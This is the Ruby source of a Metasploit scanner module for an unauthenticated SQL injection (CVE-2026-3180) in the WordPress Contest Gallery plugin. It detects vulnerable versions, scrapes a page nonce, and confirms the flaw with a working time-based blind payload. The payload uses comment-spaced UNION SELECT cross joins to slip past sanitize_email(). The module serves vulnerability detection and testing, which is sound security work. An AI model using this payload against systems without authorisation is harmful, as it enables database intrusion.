##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HTTP::Wordpress
  include Msf::Auxiliary::Scanner
  include Msf::Exploit::SQLi
  include Msf::Auxiliary::Report

  class ContestGalleryTimeBasedBlind < Msf::Exploit::SQLi::MySQLi::Common
    include ::Msf::Exploit::SQLi::TimeBasedBlindMixin

    # sanitize_email() removes parentheses, commas and spaces from cgl_mail, so
    # standard IF()/SLEEP() expressions cannot reach the query. The module block
    # places this condition in a WHERE clause that gates an expensive cross join.
    def time_blind_payload(condition)
      condition
    end
  end

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'WordPress Contest Gallery CVE-2026-3180 SQL Injection Scanner',
        'Description' => %q{
          Contest Gallery versions 28.1.4 and earlier contain an unauthenticated
          SQL injection in the cgl_mail parameter of the
          post_cg1l_resend_unconfirmed_mail_frontend AJAX action. The plugin
          inserts sanitize_email() output directly into a SQL query instead of
          using $wpdb->prepare().

          This module detects vulnerable versions using the plugin's public
          readme.txt and confirms the SQL injection with a time-based blind
          payload that avoids characters removed by sanitize_email(). The target
          must have at least one entry in the Contest Gallery user entries table
          for the vulnerable subquery to be evaluated.
        },
        'Author' => [
          '4ravind-b', # vulnerability analysis and issue report
          'Wordfence', # vulnerability discovery
          'arnavarya001' # module implementation
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-3180'],
          ['GHSA', 'rp64-3g3h-gwwv'],
          ['URL', 'https://github.com/rapid7/metasploit-framework/issues/21972'],
          ['URL', 'https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/contest-gallery/contest-gallery-2814-and-older-unauthenticated-blind-sql-injection/']
        ],
        'DisclosureDate' => '2026-10-04',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptInt.new('PAGE_ID_MIN', [true, 'Minimum page ID to probe for a Contest Gallery nonce when REST-based page discovery does not find one', 1]),
        OptInt.new('PAGE_ID_MAX', [true, 'Maximum page ID to probe for a Contest Gallery nonce when REST-based page discovery does not find one', 50])
      ]
    )
  end

  def check_host(_ip)
    unless wordpress_and_online?
      return Exploit::CheckCode::Unknown('WordPress was not detected')
    end

    checkcode = check_plugin_version_from_readme('contest-gallery', '28.1.5')
    version = checkcode.details[:version]

    if checkcode == Exploit::CheckCode::Appears
      Exploit::CheckCode::Appears(
        "Contest Gallery #{version} is in the vulnerable range (before 28.1.5)"
      )
    elsif checkcode == Exploit::CheckCode::Safe
      Exploit::CheckCode::Safe(
        "Contest Gallery #{version} is not vulnerable (fixed in 28.1.5)"
      )
    else
      checkcode
    end
  rescue Rex::ConnectionError => e
    Exploit::CheckCode::Unknown(e.message)
  end

  def run_host(ip)
    checkcode = check_host(ip)

    case checkcode
    when Exploit::CheckCode::Appears, Exploit::CheckCode::Vulnerable
      print_good(checkcode.message)
    when Exploit::CheckCode::Detected
      print_status(checkcode.message)
    when Exploit::CheckCode::Safe
      print_status(checkcode.message)
      return
    else
      vprint_status(checkcode.message)
      return
    end

    nonce, page_id = find_nonce
    unless nonce
      print_error('Contest Gallery nonce not found; cannot test SQL injection')
      return
    end
    vprint_status("Retrieved Contest Gallery nonce from page #{page_id}")

    @sqli = create_sqli(dbms: ContestGalleryTimeBasedBlind) do |payload|
      # sanitize_email() strips parentheses, commas and spaces, so the condition
      # gates UNION SELECTs that scan a double cross join of
      # information_schema.columns when true and are optimized away when false.
      # Five repeats keep the true branch above the default one-second SqliDelay.
      unions = Array.new(5) do
        'UNION/**/SELECT/**/1/**/FROM/**/information_schema.columns/**/AS/**/a/**/CROSS/**/JOIN/**/information_schema.columns/**/AS/**/b/**/WHERE/**/' + payload
      end.join('/**/')
      local = "#{Rex::Text.rand_text_alpha_lower(8)}'/**/#{unions}#"
      mail = "#{local}@#{Rex::Text.rand_text_alpha_lower(6)}.com"

      res = send_request_cgi({
        'method' => 'POST',
        'uri' => normalize_uri(target_uri.path, 'wp-admin', 'admin-ajax.php'),
        'vars_post' => {
          'action' => 'post_cg1l_resend_unconfirmed_mail_frontend',
          'cg_nonce' => nonce,
          'cgl_mail' => mail,
          'cgl_page_id' => page_id,
          'cgl_activation_key' => ''
        }
      }, 20)
      fail_with Failure::Unreachable, 'Connection failed' unless res
      unless res.code == 200 && res.body&.include?('resendConfirmationMailSent')
        fail_with Failure::UnexpectedReply, "Unexpected Contest Gallery AJAX response (HTTP #{res.code})"
      end
    end

    unless @sqli.test_vulnerable
      print_bad('Contest Gallery SQL injection test failed; target may have no user entries or SqliDelay may be too low')
      return
    end

    print_good('Contest Gallery SQL injection confirmed via time-based blind payload')
    report_vuln(
      host: ip,
      port: rport,
      proto: 'tcp',
      name: name,
      info: "#{checkcode.message}; confirmed via time-based blind SQL injection",
      refs: references
    )
  end

  def find_nonce
    res = send_request_cgi!(
      { 'uri' => normalize_uri(target_uri.path) },
      20,
      3,
      redirect_policy: :same_origin
    )
    if res&.body && (nonce = extract_nonce(res.body))
      home_page_id = res.body[/page-id-(\d+)/, 1]&.to_i || rest_page_ids.first || 1
      return [nonce, home_page_id]
    end

    page_ids = rest_page_ids
    page_ids.each do |id|
      nonce = nonce_from_page(id)
      return [nonce, id] if nonce
    end

    (datastore['PAGE_ID_MIN']..datastore['PAGE_ID_MAX']).each do |id|
      next if page_ids.include?(id)

      nonce = nonce_from_page(id)
      return [nonce, id] if nonce
    end

    nil
  end

  def nonce_from_page(page_id)
    res = send_request_cgi!(
      {
        'uri' => normalize_uri(target_uri.path),
        'vars_get' => { 'page_id' => page_id }
      },
      20,
      3,
      redirect_policy: :same_origin
    )
    return unless res&.body

    extract_nonce(res.body)
  end

  def rest_page_ids
    ids = []
    [
      { 'rest_route' => '/wp/v2/pages', 'per_page' => 100, '_fields' => 'id', 'search' => 'cg_' },
      { 'rest_route' => '/wp/v2/pages', 'per_page' => 100, '_fields' => 'id' }
    ].each do |params|
      page = 1
      seen_ids = []
      loop do
        res = send_request_cgi({
          'uri' => normalize_uri(target_uri.path),
          'vars_get' => params.merge('page' => page)
        })
        break unless res&.code == 200 && res.body

        page_ids = res.body.scan(/"id"\s*:\s*(\d+)/).flatten.map(&:to_i)
        break if page_ids.empty? || (page_ids - seen_ids).empty?

        seen_ids |= page_ids
        ids |= page_ids
        break if page_ids.length < params['per_page']

        page += 1
      end
    end
    ids
  end

  def extract_nonce(body)
    body[/CG1LAction\s*=\s*\{[^}]*"nonce"\s*:\s*"([^"]+)"/, 1]
  end
end
